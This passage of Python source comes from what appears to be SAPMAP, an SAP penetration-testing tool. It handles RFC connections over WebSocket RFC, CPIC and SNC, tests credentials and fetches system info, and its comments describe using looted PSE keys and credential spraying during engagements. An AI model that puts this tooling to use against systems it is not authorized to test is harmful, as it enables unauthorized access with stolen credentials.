    """Re-arm the wsRFC inactive banner for the next legacy fall-
    through on ``node``.

    Call this when the operator toggles the gate — flipping
    ``wsrfc_opt_in`` via the right-click 'Enable wsRFC for this
    host' action, clearing ``wsrfc_disabled``, or pinning a
    ``wsrfc_override``. Without the re-arm the next classic-CPIC
    fallback within the TTL window would be silent and the operator
    wouldn't see WHY SAPMAP didn't honour the toggle (useful when
    the toggle was ineffective because another gate still closed).
    """
    try:
        delattr(node, "_wsrfc_inactive_last_logged")
    except Exception:
        pass


def _get_connection(node: SAPNode, creds: Credentials = None,
                     host_override: str = "", *, prefer: str = ""):
    """Create an RFC connection to a node using credentials.

    `host_override` — when non-empty, use this host instead of
    `node.ip / node.hostname` for the ASHOST field.  Used when
    testing an RFC destination whose stored target host differs
    from the discovered node IP (e.g. destination points at an
    internal address the source can reach; discovery found a
    different NAT-ed IP).

    `prefer` — transport-selection hint (issue #305 PR 5b).  Distinct
    from ``execute_os_command``'s CHANNEL-layer ``prefer``:

      * ``""`` (default) — wsRFC wins when available (current behavior,
        wire-compatible with every pre-PR-5b caller).
      * ``"snc"`` — operator forces SNC + classic CPIC even when a
        wsRFC endpoint was detected.  For engagements where the
        operator looted a PSE on purpose and wants to USE SNC's trust
        boundary (not the wsRFC WSS one).
      * ``"wsrfc"`` — operator hard-requires wsRFC.  Raises
        ``RuntimeError`` if the node has no wsRFC endpoint (prevents
        a silent fall-through to CPIC when the operator explicitly
        asked for wsRFC).

    Returns an RFCConnection (context manager) from the active backend.
    """
    RFCConnection = _get_rfc_backend()

    if creds is None:
        creds = node.best_credentials()
    if creds is None:
        raise ValueError(f"No credentials available for {node.sid}")

    if host_override:
        host = host_override.strip()
    else:
        # Pick the host of the instance matching the credentials'
        # instance number — a node can carry several instances on
        # different hosts, and node.ip/node.hostname is not
        # necessarily the one we're authenticating against.
        want_nr = _norm_instance_nr(creds.instance_nr)
        host = ""
        if want_nr:
            for inst in (node.instances or []):
                # Instances may be InstanceInfo dataclasses OR plain dicts
                # (landscape import / legacy state), and instance_nr may be
                # an int — read both shapes defensively (issue #166: the
                # attribute-only access crashed on dict-shaped instances).
                if _norm_instance_nr(
                        _instance_field(inst, "instance_nr")) == want_nr:
                    # Issue #246 — consult the per-instance hostname too (same
                    # precedence the gateway path uses in sapmap_exploit), so
                    # an MS-imported instance that carries a hostname but no ip
                    # has its RFC verify reach the SAME box as the GW write.
                    host = (_instance_field(inst, "ip")
                            or _instance_field(inst, "hostname") or "")
                    break
        if not host:
            host = node.ip or node.hostname
    params = {
        "ashost": host,
        "sysnr": creds.instance_nr,
        "client": creds.client,
        "user": creds.username,
        "passwd": creds.password,
        "lang": "EN",
    }

    # SAProuter support: the NW RFC SDK natively handles routing
    if node.saprouter:
        params["saprouter"] = node.saprouter

    # SNC (Secure Network Communications): negotiate SNC when the operator
    # has fully configured the global posture (SECUDIR, sapcryptolib and
    # our own SNC identity) AND this node has an SNC partner name set
    # (node.snc_partnername, from "Add SNC Name").  _snc_params_for() owns
    # the gating rule so rfc_check_credentials stays in lockstep (#168).
    node_snc_name = (getattr(node, "snc_partnername", "") or "").strip()
    snc_params = _snc_params_for(node_snc_name)
    if snc_params:
        params.update(snc_params)
        # CommonCryptoLib locates the client PSE + cred_v2 via the SECUDIR
        # environment variable — the GSS provider reads it, the RFC params
        # don't carry it.  Mirror the configured SECUDIR into the
        # environment for the CommonCryptoLib (``snc_lib``) path; otherwise
        # the handshake fails with GSS_S_FAILURE (0x00070000) acquiring the
        # client credential (issue #167, confirmed live).  The native
        # looted-PSE path (``snc_pse``, #137) needs no SECUDIR, so only
        # mirror when a crypto lib is actually in play.
        import os as _os
        _secudir = _snc_config.get("secudir", "")
        if _secudir and snc_params.get("snc_lib"):
            _os.environ["SECUDIR"] = _secudir
        # Diagnostic is path-agnostic: native uses snc_pse, CommonCryptoLib
        # uses snc_lib, and snc_myname is optional — don't index keys that a
        # given path omits (would KeyError on the native path).
        _snc_path = "native" if snc_params.get("snc_pse") else "commoncryptolib"
        print(f"[*] {node.sid}: SNC params added to connection "
              f"(path={_snc_path}, "
              f"snc_myname={snc_params.get('snc_myname', '')!r}, "
              f"snc_partnername={snc_params.get('snc_partnername', '')!r})")
    else:
        missing = []
        if not _snc_config.get("secudir"):
            missing.append("state.snc_secudir")
        if not _snc_config.get("sapcryptolib"):
            missing.append("state.snc_sapcryptolib")
        if not _snc_config.get("identity"):
            missing.append("state.snc_identity")
        if not node_snc_name:
            missing.append("node.snc_partnername")
        #print(f"[*] {node.sid}: SNC params NOT added to connection "
        #      f"(missing: {', '.join(missing)})")

    # WebSocket RFC (issue #305): route the connection over WSS/WS instead
    # of the classic 33NN gateway when ``_wsrfc_resolve_route`` says so.
    # The helper consolidates the three gating decisions the seam used to
    # inline — operator override vs scanner verdict (via ``_wsrfc_params_for``),
    # wsRFC-vs-SAProuter asymmetry (via_saprouter tag), and the SNC / plain
    # fall-through — so that siblings (``rfc_check_credentials``,
    # ``rfc_replay_ticket``, …) can make the identical decision without
    # duplicating the logic.
    route, payload = _wsrfc_resolve_route(node, prefer=prefer)
    if route == "wsrfc":
        # SNC + wsRFC: saprfclib says "wshost takes precedence".  Warn
        # so the SNC posture classifier isn't silently misled.
        _snc_keys = [k for k in list(params) if k.startswith("snc_")]
        if _snc_keys:
            print(f"[!] {node.sid}: SNC params configured but WSRFC "
                  f"endpoint takes precedence (SNC is a CPIC-layer "
                  f"protocol; wsRFC replaces the CPIC transport) — "
                  f"SNC path NOT used for this call")
            for k in _snc_keys:
                params.pop(k, None)
        # SAProuter + wsRFC: NI_ROUTE vs HTTP CONNECT (ws_proxy_*).
        if params.get("saprouter"):
            print(f"[!] {node.sid}: SAProuter configured but WSRFC "
                  f"endpoint uses HTTP CONNECT proxying — SAProuter "
                  f"path NOT used for this call")
            params.pop("saprouter", None)
        # PR 5f — pop the scheme marker before passing to saprfclib
        # (not a valid connect() kwarg; would raise TypeError).  Keep
        # a local copy so the operator log shows the TRUE scheme —
        # wss:// vs ws:// — instead of the hardcoded "wss://" literal
        # the pre-5f log emitted for every override, lying when the
        # operator set a ``ws://`` URL.
        _ws_scheme = (payload.pop("_ws_scheme", "wss") or "wss").lower()
        params.update(payload)
        print(f"[*] {node.sid}: WSRFC transport active "
              f"(endpoint={_ws_scheme}://{payload['wshost']}:"
              f"{payload['wsport']}{payload['ws_path']}, "
              f"ws_tls_verify={payload.get('ws_tls_verify', True)})")
        # Force the pure backend — see _get_pure_rfc_backend docstring.
        RFCConnection = _get_pure_rfc_backend()
    elif route == "cpic_fallback_via_router":
        # Scanner saw wsRFC through a SAProuter tunnel (NI_RAW_IO
        # talk_mode=1) but saprfclib's wsRFC client wants an HTTP CONNECT
        # proxy, not NI_ROUTE — so a direct wsRFC dial would bypass the
        # router and fail.  Fall back to classic CPIC with the saprouter
        # kwarg intact.  Operator opt-outs: wsrfc_override (operator
        # vouches for a public endpoint reachable without the router) or
        # prefer="wsrfc" (dispatch-ladder opt-in once PR 5b lands the
        # operator-facing kwarg).
        print(f"[!] {node.sid}: WSRFC was discovered via SAProuter tunnel "
              f"but authenticated wsRFC cannot tunnel through SAProuter "
              f"(saprfclib wants HTTP CONNECT, not NI_ROUTE) — falling "
              f"back to classic CPIC through the router")
    elif route == "cpic_fallback_plain_http":
        # PR 5d: scanner confirmed a reachable wsRFC endpoint over plain
        # HTTP (scheme=ws), but saprfclib.connect_ws unconditionally wraps
        # the socket in TLS — a direct dial would blow up at the TLS
        # handshake with SSLError WRONG_VERSION_NUMBER.  Fall back to
        # classic CPIC on the 33NN gateway.  Operator opt-outs:
        # wsrfc_override (supply a wss:// URL on an alternate ICM port)
        # or prefer="wsrfc" (dispatch-ladder opt-in — _wsrfc_resolve_route
        # returns ERROR with an actionable message there, so this branch
        # never fires in that path).
        info = getattr(node, "wsrfc_info", None) or {}
        _ep = info.get("endpoint_url") or (
            f"ws://{info.get('host', '?')}:{info.get('port', '?')}"
            f"{info.get('path', '/sap/bc/rfc')}")
        print(f"[!] {node.sid}: WSRFC endpoint is plain HTTP ({_ep}) "
              f"but saprfclib.connect_ws is TLS-only — falling back to "
              f"classic CPIC on the 33NN gateway.  To use wsRFC set "
              f"wsrfc_override to a wss:// URL, or (long term) wait for "
              f"saprfclib to grow a ws:// code path")
    elif route == "snc_override":
        # Operator-forced SNC + classic CPIC via prefer="snc" (PR 5b).
        # Classic-CPIC path carries both SNC and SAProuter intact —
        # which is a supported combo on the NW RFC SDK.
        print(f"[*] {node.sid}: WSRFC endpoint available but operator "
              f"prefer='snc' — using SNC+CPIC transport (looted-PSE "
              f"posture) instead of wsRFC")
    elif route == "error":
        raise RuntimeError(f"{node.sid}: {payload}")
    else:
        # "legacy" — no wsRFC configured (or operator hasn't opted in).
        # PR 5f review finding #7 + PR 5g: when a scanner verdict exists
        # but the dispatcher still landed here, print one proof-of-effect
        # line explaining WHICH gate is closed so operators can tell:
        #   * wsrfc_disabled=True → operator forced off (PR 5f)
        #   * wsrfc_opt_in=False  → default opt-in posture (PR 5g)
        # Both silent-legacy branches were pre-5f/5g indistinguishable
        # from "wsRFC never detected".  Also clear any stale
        # ``wsrfc_last_dial_error`` the operator just worked around —
        # redundant with the REST-handler clear, kept here so a scripting
        # / MCP toggle also unsticks the red row.
        if bool(getattr(node, "wsrfc_available", False)):
            if bool(getattr(node, "wsrfc_disabled", False)):
                # Issue #328 follow-up: dedup via _emit_wsrfc_inactive_once
                # — this banner used to fire on every _get_connection call
                # (~50/min during a File Browser session on A4H).
                _emit_wsrfc_inactive_once(
                    node, "disabled",
                    f"[*] {node.sid}: wsRFC endpoint detected but "
                    f"operator-disabled — routing via classic CPIC "
                    f"(wsrfc_disabled=True)")
            elif not bool(getattr(node, "wsrfc_opt_in", False)) and \
                    not (getattr(node, "wsrfc_override", "") or "").strip():
                # Rebase resolution (#331 on top of #329):
                # keep the #329 dedup wrapper + use #331's scrubbed
                # banner string ("PR 5g" removed — internal label, not
                # for operators).
                _emit_wsrfc_inactive_once(
                    node, "opt_in_default",
                    f"[*] {node.sid}: wsRFC endpoint detected but "
                    f"INACTIVE (opt-in required) — routing via "
                    f"classic CPIC.  Right-click &rarr; 'Enable wsRFC for "
                    f"this host' to activate, or pin a wsrfc_override URL")
            try:
                if getattr(node, "wsrfc_last_dial_error", ""):
                    node.wsrfc_last_dial_error = ""
            except Exception:
                pass

    conn = RFCConnection(sdk_path=_sdk_path, **params)
    if route == "wsrfc":
        # PR 5f — force-eager the wsRFC dial here so TLS / network errors
        # surface at the seam (where we know it's wsRFC), not inside the
        # caller's ``with`` block (where they'd see a bare RFCError and
        # not know whether to toggle wsRFC-side knobs or CPIC-side knobs).
        # Stamp the error onto ``node.wsrfc_last_dial_error`` so the GUI
        # detail panel can surface it without the operator grepping the log.
        #
        # NO auto-fallback to classic CPIC on failure — that would downgrade
        # a secret-bearing request (project memory ``btp_tls_certifi_238``:
        # "never auto-downgrade TLS on secret-bearing request").  The
        # re-raised error names the three operator remedies so a self-signed
        # lab cert isn't a dead-end.
        #
        # Catch both the raw SSL/network exceptions (when something ever
        # raises them directly) AND the pure backend's ``RFCError`` wrap
        # (``modules/protocols/sap_rfc_pure.py:280`` catches every non-
        # ``SapRfcError`` exception and re-raises as
        # ``RFCError("saprfclib connect failed: <orig>")``) — which is
        # what the SSL / network failures reach us as via the lab repro
        # at 192.168.2.209:8080 when saprfclib tries to TLS-wrap a plain
        # ``ws://`` endpoint.
        # sap_rfc_pure is always importable (pure Python, no optional deps),
        # so the lazy import is safe; the try/except is a belt-and-braces
        # guard against a hypothetical refactor that moves the class.
        try:
            from sap_rfc_pure import RFCError as _RFCError
        except Exception:
            _RFCError = type("_RFCError_placeholder", (Exception,), {})
        # PR 5f review finding #8 fix: narrow the catch to transport-level
        # failures only.  The pure backend at ``sap_rfc_pure.py:280`` wraps
        # non-``SapRfcError`` exceptions (SSL/network) as a GENERIC
        # ``RFCError(f"saprfclib connect failed: ...")``, while real
        # SAP-layer errors become SUBCLASSES (``LogonError``,
        # ``CommunicationError``, …) via ``_translate_exception``.  Catching
        # all ``RFCError`` would wrap a bad-password LogonError with
        # misleading "Trust wsRFC cert / Disable wsRFC" remedies that
        # don't address the real cause.  We filter inside the handler:
        # only ``type(e) is _RFCError`` AND the sentinel prefix counts as
        # transport failure; subclasses re-raise unwrapped.
        _wsrfc_catch = (_ssl.SSLError, ConnectionError, OSError,
                        _socket.timeout, TimeoutError, _RFCError)
        _open = getattr(conn, "open", None)
        if _open is None:
            # Test fixtures (e.g. ``_CapturingFakeRFCConn``) ship a bare
            # object without lifecycle methods — nothing to eager-dial, and
            # the caller doesn't ``with`` on them.  Skip the eager-dial
            # guard; the ``_wsrfc_last_dial_error = ""`` clear below is
            # the only side-effect we still want.
            try:
                node.wsrfc_last_dial_error = ""
            except Exception:
                pass
            return conn
        try:
            _open()
            # PR 5h follow-up (2026-12-14 lab bug: "ping returned False
            # msg=the wRFC LOGON authenticated but the function call
            # embedded in it failed: Name or password is incorrect
            # (repeat logon)").
            #
            # saprfclib defers the wRFC LOGON to the first function call
            # (RFCPING, get_attributes, …) on a wsRFC transport — the
            # HTTP Upgrade in connect_ws() establishes the WebSocket but
            # does NOT yet carry the credential frame.  Force the LOGON
            # NOW by asking for the connection attributes, so any
            # LOGON-time rejection (password-expiration, security-
            # policy denial, auth-method mismatch — all observed in the
            # field on modern NW kernels) surfaces at the dial seam
            # where we KNOW it's a wsRFC call.  Without this, the error
            # lands at ping_verbose() with no wsRFC context and the
            # operator can't tell whether to flip wsRFC-side knobs or
            # CPIC-side knobs.
            #
            # Not every backend / test fixture ships get_attributes();
            # treat its absence as "this backend handles its own LOGON
            # eagerly, nothing to do here".
            _get_attrs = getattr(conn, "get_attributes", None)
            if _get_attrs is not None:
                _get_attrs()
        except _wsrfc_catch as e:
            # Subclass of RFCError (LogonError / CommunicationError /
            # ABAPRuntimeError / ExternalRuntimeError / …) is an
            # SAP-layer error, not a transport failure — re-raise
            # unwrapped so the operator sees the real cause (e.g. "name
            # or password incorrect") instead of our wsRFC-specific
            # remedy list.  Stamp the error on the node either way so
            # the GUI still surfaces it.
            #
            # EXCEPT for the specific wsRFC pattern "LOGON authenticated
            # but the function call embedded in it failed" (raised as
            # ABAPRuntimeError via saprfclib's AbapSystemFailure → our
            # _translate_exception).  That one IS wsRFC-specific — the
            # server authenticated the LOGON frame but rejected the
            # embedded RFCPING, which is a modern-kernel quirk whose
            # root cause has NOT been pinned to any single mechanism
            # (earlier revisions guessed at CODVN=H hash-version
            # enforcement — disconfirmed on A4H 2026-12-14; more likely
            # candidates are password-expiration policy and per-user
            # security-policy settings).  Intercept it with a crisp
            # "classic CPIC works; flip Disable wsRFC" remedy — same
            # shape as a transport failure.  Everything ELSE
            # (LogonError, CommunicationError, real credential-wrong
            # errors) re-raises unwrapped.
            _msg = str(e)
            _is_wsrfc_embedded_logon = (
                isinstance(e, _RFCError)
                and type(e) is not _RFCError
                and ("LOGON authenticated but the function call embedded"
                     in _msg))
            if isinstance(e, _RFCError) and (
                    type(e) is not _RFCError
                    or not str(e).startswith("saprfclib connect failed")):
                if not _is_wsrfc_embedded_logon:
                    try:
                        node.wsrfc_last_dial_error = f"{type(e).__name__}: {e}"
                    except Exception:
                        pass
                    try:
                        conn.close()
                    except Exception:
                        pass
                    raise
                # Fall through to the wsRFC-remedy path below with a
                # tailored message set.  Build etext from THIS exception.
                etext = f"{type(e).__name__}: {e}"
                try:
                    node.wsrfc_last_dial_error = etext
                except Exception:
                    pass
                try:
                    conn.close()
                except Exception:
                    pass
                raise RuntimeError(
                    f"{node.sid}: wsRFC LOGON authenticated but the embedded "
                    f"RFCPING was rejected by the server ({etext}).\n"
                    f"  The WebSocket upgrade's basic-auth check and the "
                    f"LOGON frame's credential TLV both passed (the reply "
                    f"carries a populated SID tag), but the embedded "
                    f"function call was then refused with a credential-"
                    f"level error.  Observed on modern S/4 kernels; exact "
                    f"root cause depends on the target's SAP configuration "
                    f"and the user's USR02 state.  Known contributing "
                    f"factors:\n"
                    f"    - password past the policy's expiration window "
                    f"(login/password_expiration_time) — classic CPIC "
                    f"resolves this interactively via the SAPgui password-"
                    f"change dialog; wsRFC has no such dialog and the ICF "
                    f"handler rejects with 'repeat logon'.\n"
                    f"    - the user's SECURITY POLICY restricting HTTP / "
                    f"wsRFC auth even when classic CPIC is permitted.\n"
                    f"    - PWDSALTEDHASH missing, the user type blocking "
                    f"non-interactive RFC, or an S_RFC authority gap on "
                    f"RFCPING specifically.\n"
                    f"  SAPMAP does NOT auto-fall-back to classic CPIC on "
                    f"this error (would downgrade a secret-bearing "
                    f"request; see project memory btp_tls_certifi_238).  "
                    f"Operator remedies, pick one:\n"
                    f"  (a) GUI ctx-menu → 'Disable wsRFC for this host' "
                    f"(RECOMMENDED — classic CPIC on the 33NN dispatcher "
                    f"accepts the same credentials; lab-verified against "
                    f"this exact kernel on 2026-12-14.  REST: POST "
                    f"/api/node/{node.sid}/set_wsrfc_override with "
                    f"wsrfc_disabled=true).\n"
                    f"  (b) Verify the user's USR02 state in SU01 — in "
                    f"particular PWDCHGDATE vs the system's "
                    f"login/password_expiration_time, the assigned "
                    f"SECURITY POLICY, and the user type (dialog vs "
                    f"service/system).  Resetting the password often "
                    f"unsticks the embedded check.\n"
                    f"  (c) Use a service user with no password-expiration "
                    f"policy applied (user type B/S), or route through "
                    f"SNC+CPIC if the engagement requires this specific "
                    f"user identity over an encrypted transport."
                ) from e
            etext = f"{type(e).__name__}: {e}"
            try:
                node.wsrfc_last_dial_error = etext
            except Exception:
                pass  # test fixtures may pass a mock without the field
            try:
                conn.close()
            except Exception:
                pass
            raise RuntimeError(
                f"{node.sid}: wsRFC dial failed ({etext}).\n"
                f"  wsRFC is the default transport when the scanner finds "
                f"/sap/bc/rfc on this node.  SAPMAP does NOT auto-fall-back "
                f"to classic CPIC on this error (would downgrade a "
                f"secret-bearing request; see project memory "
                f"btp_tls_certifi_238).  Operator remedies, pick one:\n"
                f"  (a) GUI ctx-menu → 'Trust wsRFC cert for this host' "
                f"(disables TLS verify — lab self-signed certs only; "
                f"REST: POST /api/node/{node.sid}/set_wsrfc_override "
                f"with wsrfc_tls_verify=false).\n"
                f"  (b) GUI ctx-menu → 'Disable wsRFC for this host' "
                f"(pins this node on classic CPIC permanently; REST: POST "
                f"/api/node/{node.sid}/set_wsrfc_override with "
                f"wsrfc_disabled=true).\n"
                f"  (c) Set wsrfc_override to a different URL "
                f"(e.g. wss:// on another ICM port with a trusted cert)."
            ) from e
        else:
            # Dial succeeded — clear any stale error from a previous attempt.
            try:
                node.wsrfc_last_dial_error = ""
            except Exception:
                pass
    return conn


# ---------------------------------------------------------------------------
# Test connection
# ---------------------------------------------------------------------------

def test_connection(node: SAPNode, creds: Credentials = None,
                     host_override: str = "",
                     return_error: bool = False):
    """Test if credentials work by opening a connection and pinging.

    `host_override` — force the ASHOST value (see `_get_connection`).
    Used to test RFC destinations against their RFCDES-stored host
    rather than the node's discovered IP, which can differ when the
    landscape uses multiple network paths (internal vs NAT).

    `return_error` — when True, return a ``(ok: bool, err_msg: str)``
    tuple so the caller can surface the full failure reason instead of
    a bare False.  Default stays ``bool`` for the many existing
    boolean-returning call sites.  The error message carries whatever
    text the dial seam raised — in particular the wsRFC embedded-LOGON
    remedy paragraph (password-expiration / security-policy / UCON /
    ``rfc/websocket/external_active`` / "Disable wsRFC for this host"),
    which previously got stringified to print-log only and never
    reached the operator's Test Connection modal.
    """
    host_label = host_override or (node.ip or node.hostname)
    try:
        with _get_connection(node, creds,
                              host_override=host_override) as conn:
            # Prefer ping_verbose() so we can distinguish the SM59
            # "Cancel + No RFC authorization for function module
            # RFCPING" case (role-limited user like TMSADM logged on
            # successfully but has no S_RFC for RFCPING) from a real
            # session failure.  Both SM59 modes of "did we log on"
            # answer YES the moment the target accepted the creds —
            # the auth denial only proves the *function module* call
            # was refused, not the logon.
            try:
                ok, err_key, err_msg = conn.ping_verbose()
            except AttributeError:
                # Older RFCConnection without ping_verbose — fall back.
                ok = conn.ping()
                err_key, err_msg = "", ""
            if not ok:
                is_auth_denied = (
                    err_key == "RFC_NO_AUTHORITY"
                    or "no rfc authorization" in (err_msg or "").lower()
                    or "no authorization" in (err_msg or "").lower()
                    and "rfcping" in (err_msg or "").lower())
                # saprfclib's _rfcping_ok (pure backend) raises ValueError
                # when the standalone RFCPING reply doesn't carry the
                # expected 0x0420 return-code TLV.  Seen on WAS 7.00 /
                # kernel 700 — a kernel saprfclib 0.2.5 has never been
                # live-tested against.  The LOGON embeds its own RFCPING
                # parsed by a more forgiving walker and already READY'd
                # the session, so reaching the standalone ping proves the
                # credentials authenticated.  Mirrors the same "open ok,
                # ping false" success heuristic used by the sibling
                # rfc_check_credentials spray path (lines 2050-2054).
                is_ping_unparseable = (err_key == "RFC_PING_PARSE_ERROR")
                if is_auth_denied:
                    ok = True
                    print(f"[+] Connection test OK for {node.sid} "
                          f"(host={host_label}, user="
                          f"{creds.username if creds else '?'}, "
                          f"client={creds.client if creds else '?'}, "
                          f"inst={creds.instance_nr if creds else '?'})"
                          f" — RFCPING auth denied (role-limited "
                          f"user), but logon succeeded")
                elif is_ping_unparseable:
                    ok = True
                    print(f"[+] Connection test OK for {node.sid} "
                          f"(host={host_label}, user="
                          f"{creds.username if creds else '?'}, "
                          f"client={creds.client if creds else '?'}, "
                          f"inst={creds.instance_nr if creds else '?'})"
                          f" — standalone RFCPING reply unparseable "
                          f"(pre-NW-7.5 kernel?); logon already "
                          f"authenticated")
                else:
                    cred_ctx = ""
                    if creds:
                        cred_ctx = (f", user={creds.username}, "
                                    f"client={creds.client}, "
                                    f"inst={creds.instance_nr}")
                    print(f"[-] Connection test failed for {node.sid} "
                          f"(host={host_label}{cred_ctx}): "
                          f"ping returned False"
                          f"{f' key={err_key}' if err_key else ''}"
                          f"{f' msg={err_msg}' if err_msg else ''}")
            if ok and creds:
                creds.verified = True
                if err_key not in ("RFC_NO_AUTHORITY", "RFC_PING_PARSE_ERROR"):
                    print(f"[+] Connection test OK for {node.sid} "
                          f"(host={host_label}, user={creds.username}, "
                          f"client={creds.client}, "
                          f"inst={creds.instance_nr})")
            if return_error:
                if ok:
                    return True, ""
                detail = "ping returned False"
                if err_key:
                    detail += f" ({err_key})"
                if err_msg:
                    detail += f": {err_msg}"
                return False, detail
            return ok
    except Exception as e:
        err = format_rfc_exception(e)
        # Surface the full credential context on failure so the operator
        # can tell WHICH user/client we tried — otherwise "logon failed
        # for host=X" is ambiguous when multiple test_connection calls
        # fire against different clients / usernames in a row.
        cred_ctx = ""
        if creds:
            cred_ctx = (f", user={creds.username}, "
                        f"client={creds.client}, "
                        f"inst={creds.instance_nr}")
        print(f"[-] Connection test failed for {node.sid} "
              f"(host={host_label}{cred_ctx}): {err}")
        if "password" in err.lower() or "logon" in err.lower():
            print(f"    Check username/password and client number")
        elif "communication" in err.lower() or "connect" in err.lower():
            print(f"    Check host/instance number — cannot reach the system")
        elif "library" in err.lower() or "sdk" in err.lower() or "load" in err.lower():
            print(f"    SAP NW RFC SDK not found — set the SDK path in settings")
        if return_error:
            # `err` already carries the full exception text — the dial
            # seam's wsRFC-remedy RuntimeError, a LogonError's own
            # message, a transport error's reason.  Pass it up verbatim
            # so the Test Connection modal shows the whole remedy
            # paragraph instead of a hardcoded "Failed".
            return False, err
        return False


# ---------------------------------------------------------------------------
# Authenticated RFC_SYSTEM_INFO (issue #167 — SNC-aware system info)
# ---------------------------------------------------------------------------

def get_rfc_system_info(node: SAPNode, creds: Credentials = None,
                        host_override: str = "") -> dict:
    """Fetch RFC_SYSTEM_INFO over an AUTHENTICATED RFC logon.

    This is the SNC-capable counterpart to the anonymous Stage-0 /
    legacy raw-NI probes in ``sap_rfc_sysinfo_probe`` / ``sap_rfc_system_info``
    (issue #167).  It goes through :func:`_get_connection`, which injects the
    SNC parameters (``snc_lib`` / ``snc_myname`` / ``snc_partnername``) whenever
    the global SNC posture is configured (``set_snc_config``) *and* this node
    carries an SNC partner name.  With ``snc_lib`` set, the active backend
    connects on the SNC gateway port (saprfclib: ``4800 + sysnr``), so the
    call traverses the SNC layer transparently.

    A truly anonymous RFC_SYSTEM_INFO is not possible over SNC — the SNC
    transport comes up but the application-layer logon still runs, so valid
    credentials (or an SNC-SSO cert mapped to a user) are required.  Hence
    this is the authenticated path; discovery classifies SNC-only systems
    separately when no credentials are available.

    Returns a normalized dict:
      ``{sid, hostname, ip, os_type, db_type, kernel, sap_release,
         snc (bool), source, error}``
    where ``source`` is ``"rfcsi_snc_auth"`` when SNC was negotiated, else
    ``"rfcsi_auth"``; ``error`` is non-empty on failure (all other fields
    blank).
    """
    out = {"sid": "", "hostname": "", "ip": "", "os_type": "", "db_type": "",
           "kernel": "", "sap_release": "", "snc": False, "source": "",
           "error": ""}
    node_snc_name = (getattr(node, "snc_partnername", "") or "").strip()
    snc_on = bool(_snc_params_for(node_snc_name))
    out["snc"] = snc_on
    try:
        with _get_connection(node, creds, host_override=host_override) as conn:
            info = conn.call("RFC_SYSTEM_INFO")
            exp = info.get("RFCSI_EXPORT", info) if isinstance(info, dict) else {}
            if not isinstance(exp, dict):
                exp = {}

            def _g(k):
                return (exp.get(k, "") or "").strip()

            out["sid"] = _g("RFCSYSID")
            out["hostname"] = _g("RFCHOST2") or _g("RFCHOST")
            out["os_type"] = _g("RFCOPSYS")
            out["db_type"] = _g("RFCDBSYS")
            out["kernel"] = _g("RFCKERNRL")
            out["sap_release"] = _g("RFCSAPRL")
            out["ip"] = _g("RFCIPV6ADDR") or _g("RFCIPADDR")
            out["source"] = "rfcsi_snc_auth" if snc_on else "rfcsi_auth"
    except Exception as e:
        out["error"] = format_rfc_exception(e)
    return out


def _extract_rfcsi_fields(call_result) -> dict:
    """Normalise an RFC_SYSTEM_INFO call result into the posture dict's
    field subset (issue #167).  Shared with ``get_rfc_system_info`` —
    same RFCSI_EXPORT shape, same fallback precedence
    (``RFCHOST2`` falls back to ``RFCHOST``; ``RFCIPV6ADDR`` falls back
    to ``RFCIPADDR``).
    """
    if isinstance(call_result, dict):
        exp = call_result.get("RFCSI_EXPORT", call_result)
    else:
        exp = {}
    if not isinstance(exp, dict):
        exp = {}

    def _g(k):
        return (exp.get(k, "") or "").strip()

    return {
        "sid":         _g("RFCSYSID"),
        "hostname":    _g("RFCHOST2") or _g("RFCHOST"),
        "os_type":     _g("RFCOPSYS"),
        "db_type":     _g("RFCDBSYS"),
        "kernel":      _g("RFCKERNRL"),
        "sap_release": _g("RFCSAPRL"),
        "ip":          _g("RFCIPV6ADDR") or _g("RFCIPADDR"),
    }


def _scrub_secrets(msg: str, *, password: str = "", pin: str = "",
                    ws_proxy_pass: str = "") -> str:
    """Replace known secrets with ``***`` in an error message before it
    leaves an authenticated probe (issues #167, #305).  Called on every
    path that attaches an exception message to the returned dict —
    PSE PINs, app-layer passwords, and WSS forward-proxy credentials
    must never reach stdout or the state file.

    Trivially-short secrets (<3 chars) are left alone because
    substring-masking them would blanket-mask unrelated 1-2 character
    runs in the error text.
    """
    out = msg or ""
    for secret in (password, pin, ws_proxy_pass):
        if secret and len(secret) >= 3:
            out = out.replace(secret, "***")
    return out


def _classify_snc_error(exc) -> tuple:
    """Classify a saprfclib / NW-SDK exception into a probe *phase* for
    the SNC-aware RFC_SYSTEM_INFO classifier (issue #167).

    Returns ``(phase, raw_msg)`` where ``phase`` is one of:

    * ``"snc_handshake"`` — SNC transport came up unhappy (crypto
      handshake rejected, PSE problem, GSS_S_FAILURE, CommonCryptoLib
      refused us).  The classifier emits
      ``snc_posture="enforced_handshake_failed"``.
    * ``"logon"`` — SNC transport OK, application-layer logon rejected
      (RFC_LOGON_FAILURE, wrong user/password, user locked).  The
      classifier emits ``snc_posture="enforced_logon_failed"``.
    * ``"transport"`` — network-layer error that does NOT prove
      anything about the target's SNC posture (reset, timeout, CMALLC,
      network unreachable).  The classifier treats this as transient
      and does NOT emit an ``enforced_*`` verdict.

    The caller must scrub the returned message via ``_scrub_secrets``
    before letting it leave the module.
    """
    raw = format_rfc_exception(exc)
    low = (raw or "").lower()

    # PseError (saprfclib) is a pure SNC-stack problem — the native
    # path's RSA-only guard, or a malformed looted PSE.
    if "pseerror" in low or "only rsa keys are supported" in low:
        return ("snc_handshake", raw)

    # Transport-class first — a reset that happens to mention 'snc' in
    # its message must not be upgraded to 'snc_handshake'.
    for marker in ("timeout", "timed out", "connection reset",
                   "network unreachable", "cmallc", "no route to host",
                   "connection refused"):
        if marker in low:
            return ("transport", raw)

    # Logon-class — target accepted SNC but rejected creds.
    if ("rfc_logon_failure" in low
            or "logon failed" in low
            or "no authorization" in low
            or "name or password" in low
            or "user is locked" in low
            or "password is incorrect" in low):
        return ("logon", raw)

    # SNC / GSS / PSE family.
    if ("snc" in low or " gss" in low or "gss_" in low
            or "pse " in low
            or "rfc_communication_failure" in low):
        return ("snc_handshake", raw)

    # Default: conservative — don't claim the target rejected our logon
    # just because we can't classify the message.
    return ("snc_handshake", raw)


def rfc_system_info_over_snc(host: str, sysnr, snc_partnername: str,
                              *, client: str = "000", user: str = "",
                              password: str = "", saprouter: str = "",
                              timeout: int = 10) -> dict:
    """Issue #167 — standalone SNC-aware RFC_SYSTEM_INFO.

    Raw-arg sibling of :func:`get_rfc_system_info` for scanner call
    sites that do not hold a SAPNode.  Resolves the SNC parameters via
    the shared ``_snc_params_for`` gate (operator posture + active
    looted ``SNCCredential``), opens a saprfclib / NW-SDK connection on
    the SNC gateway port (saprfclib auto-derives ``4800 + sysnr``), and
    returns a dict shaped::

        {"sid", "hostname", "ip", "os_type", "db_type",
         "kernel", "sap_release",
         "snc":   bool,     # True iff merged params actually carried
